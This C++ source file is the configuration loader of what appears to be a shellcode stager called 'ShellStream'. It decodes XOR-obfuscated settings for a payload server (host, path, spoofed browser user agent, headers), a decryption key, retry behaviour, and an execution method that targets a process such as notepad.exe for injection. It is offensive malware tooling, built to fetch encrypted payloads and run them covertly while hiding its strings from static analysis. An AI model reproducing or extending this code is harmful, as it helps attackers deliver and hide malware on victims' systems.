#include "config.h"

#include "util.h"

#if __has_include("config_generated.h")
#include "config_generated.h"
#define SS_HAS_GENERATED_CONFIG 1
#endif

namespace {

#ifdef SS_HAS_GENERATED_CONFIG
std::wstring decode_field(const wchar_t* data, uint32_t length) {
  return util::decode_wide(data, static_cast<size_t>(length), ssgen::kStrKey);
}
#endif

}  // namespace

LoaderConfig load_config() {
  LoaderConfig config;

#ifdef SS_HAS_GENERATED_CONFIG
  config.host = decode_field(ssgen::kHost, ssgen::kHostLen);
  config.port = ssgen::kPort;
  config.path = decode_field(ssgen::kPath, ssgen::kPathLen);
  config.https = ssgen::kHttps;
  config.user_agent = decode_field(ssgen::kUserAgent, ssgen::kUserAgentLen);
  config.header_name = decode_field(ssgen::kHeaderName, ssgen::kHeaderNameLen);
  config.header_value = decode_field(ssgen::kHeaderValue, ssgen::kHeaderValueLen);
  config.encryption = static_cast<EncryptionAlgo>(ssgen::kEncryptionAlgo);
  config.key.resize(ssgen::kKeyLen);
  for (uint32_t i = 0; i < ssgen::kKeyLen; ++i) {
    config.key[i] = static_cast<uint8_t>(ssgen::kKeyEnc[i] ^ ssgen::kStrKey);
  }
  config.retry_delay_ms = ssgen::kRetryDelayMs;
  config.max_attempts = ssgen::kMaxAttempts;
  config.execution = static_cast<ExecutionMethod>(ssgen::kExecMethod);
  config.target_process = decode_field(ssgen::kTargetProcess, ssgen::kTargetProcessLen);
#else
  // Placeholder config used only for manual/CMake builds without the builder.
  config.host = L"127.0.0.1";
  config.port = 8080;
  config.path = L"/payload.bin";
  config.https = false;
  config.user_agent =
      L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      L"(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36";
  config.header_name = L"";
  config.header_value = L"";
  config.encryption = EncryptionAlgo::Xor;
  static const char kDefaultKey[] = "ShellStream-dev-key";
  const uint8_t* key_begin = reinterpret_cast<const uint8_t*>(kDefaultKey);
  config.key.assign(key_begin, key_begin + sizeof(kDefaultKey) - 1);
  config.retry_delay_ms = 5000;
  config.max_attempts = 0;
  config.execution = ExecutionMethod::Thread;
  config.target_process = L"C:\\Windows\\System32\\notepad.exe";
#endif

  return config;
}
